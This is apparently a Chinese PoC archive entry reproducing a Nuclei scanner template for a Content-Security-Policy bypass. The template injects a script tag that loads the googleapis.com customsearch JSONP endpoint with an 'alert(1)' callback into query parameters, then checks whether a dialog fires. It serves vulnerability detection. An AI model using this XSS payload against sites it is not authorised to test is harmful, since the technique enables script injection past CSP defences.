---
title: 'googleapis-customsearch-csp-bypass: Content-Security-Policy Bypass - Google APIs Custom Search'
cve: ''
severity: 中危
type: ''
vendor: ''
product: googleapis customsearch csp bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/googleapis-customsearch-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/JlZ8xsj8pC9o6H7BL5xPKvKpIg-35RQDHueRwW-EO01fSQM_l-rVAUroX_3JJZN_rH7AKYTHMGdRVC1MHHrQM5UIIe8Yr1nluo1_4FOS08RlZW_8bAhC8zmN02UwDyqhppRWiDDfkYM
references:
- https://www.googleapis.com/customsearch/v1?callback=alert(1)
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://blog.criticalthinkingpodcast.io/p/nahamcon-csp-bypasses
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://ccsecuritytraining.com/bypassing-csp-via-ajax-googleapis-com/
- https://www.youtube.com/watch?v=tTK4SZXB734
- https://github.com/Mehdi0x90/Web_Hacking/blob/main/CSP%20Bypass.md
- https://developers.google.com/custom-search/v1/overview
- https://developers.google.com/custom-search/v1/site_restricted_api
---

# googleapis-customsearch-csp-bypass: Content-Security-Policy Bypass - Google APIs Custom Search

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JlZ8xsj8pC9o6H7BL5xPKvKpIg-35RQDHueRwW-EO01fSQM_l-rVAUroX_3JJZN_rH7AKYTHMGdRVC1MHHrQM5UIIe8Yr1nluo1_4FOS08RlZW_8bAhC8zmN02UwDyqhppRWiDDfkYM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：googleapis customsearch csp bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: googleapis-customsearch-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google APIs Custom Search
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,googleapis-customsearch,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "googleapis.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: googleapis_customsearch_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://www.googleapis.com/customsearch/v1?callback=alert(1)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "googleapis_customsearch_csp_xss == true"
# digest: 4b0a004830460221008dfe9f8c973f13fd53e8ac660738517b65782ce15aebebe367b5acf98ddab096022100c6d20f9636c59cc9630fed4bd026e838ef4a6ccd3c686860435e58045bf1f297:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_googleapis-customsearch-csp-bypass-content-security-policy-bypass-google-apis-custom-searc.yaml`](../../pocs/2025/2025_googleapis-customsearch-csp-bypass-content-security-policy-bypass-google-apis-custom-searc.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/googleapis-customsearch-csp-bypass.yaml
- https://www.googleapis.com/customsearch/v1?callback=alert(1)
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://blog.criticalthinkingpodcast.io/p/nahamcon-csp-bypasses
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://ccsecuritytraining.com/bypassing-csp-via-ajax-googleapis-com/
- https://www.youtube.com/watch?v=tTK4SZXB734
- https://github.com/Mehdi0x90/Web_Hacking/blob/main/CSP%20Bypass.md
- https://developers.google.com/custom-search/v1/overview
- https://developers.google.com/custom-search/v1/site_restricted_api
